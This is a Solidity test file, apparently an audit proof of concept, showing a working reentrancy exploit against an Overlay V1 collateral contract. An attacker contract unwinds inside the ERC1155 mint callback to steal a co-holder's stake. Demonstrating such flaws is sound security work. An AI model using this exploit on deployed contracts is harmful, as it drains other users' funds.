// SPDX-License-Identifier: MIT
pragma solidity 0.8.7;

import "./BaseA.sol";

/// Attacker: an ordinary trader contract. It builds into the same position id as the victim (same market, side,
/// leverage, block) and unwinds from inside the ERC1155 mint callback, while totalSupply(id) still excludes the
/// freshly minted shares (OZ 4.3.2 ERC1155Supply updates _totalSupply after the acceptance check).
contract ReentrantTraderA {
    OverlayV1OVLCollateral public collateral;
    OverlayTokenNew public ovl;
    bool entered;

    constructor(OverlayV1OVLCollateral _c, OverlayTokenNew _o) {
        collateral = _c; ovl = _o;
        _o.approve(address(_c), type(uint256).max);
    }

    function attack(address market, uint amount) external returns (uint id) {
        id = collateral.build(market, amount, 1, true, 0);
    }

    function onERC1155Received(address, address from, uint256 id, uint256 amount, bytes calldata) external returns (bytes4) {
        if (!entered && from == address(0)) {
            entered = true;
            collateral.unwind(id, amount);
        }
        return this.onERC1155Received.selector;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155BatchReceived.selector;
    }

    function supportsInterface(bytes4) external pure returns (bool) { return true; }
}

contract A01_BuildCallbackReentrancy is BaseA {

    ReentrantTraderA attacker;

    function setUp() public {
        deployDefault();
        attacker = new ReentrantTraderA(collateral, ovl);
        ovl.mint(address(attacker), 1_000e18);
    }

    function test_A01_reenterUnwindInMintCallbackStealsCoHolderStake() public {
        // victim builds 1000 OVL long x1
        vm.prank(alice);
        uint idV = collateral.build(address(market), 1_000e18, 1, true, 0);

        // attacker builds the same amount in the same block -> same position id
        uint before = ovl.balanceOf(address(attacker));
        uint idA = attacker.attack(address(market), 1_000e18);
        require(idA == idV, "same position id");
        uint afterBal = ovl.balanceOf(address(attacker));

        // attacker paid 1000 and got back ~2x: the victim's stake
        require(afterBal > before + 900e18, "attacker did not profit");
        require(collateral.balanceOf(address(attacker), idA) == 0, "attacker holds no shares");

        // victim is left with almost nothing
        vm.warp(block.timestamp + 60);
        uint vBefore = ovl.balanceOf(alice);
        uint sh = collateral.balanceOf(alice, idV);
        vm.prank(alice);
        collateral.unwind(idV, sh);
        uint got = ovl.balanceOf(alice) - vBefore;
        require(got < 50e18, "victim kept her stake");
    }
}
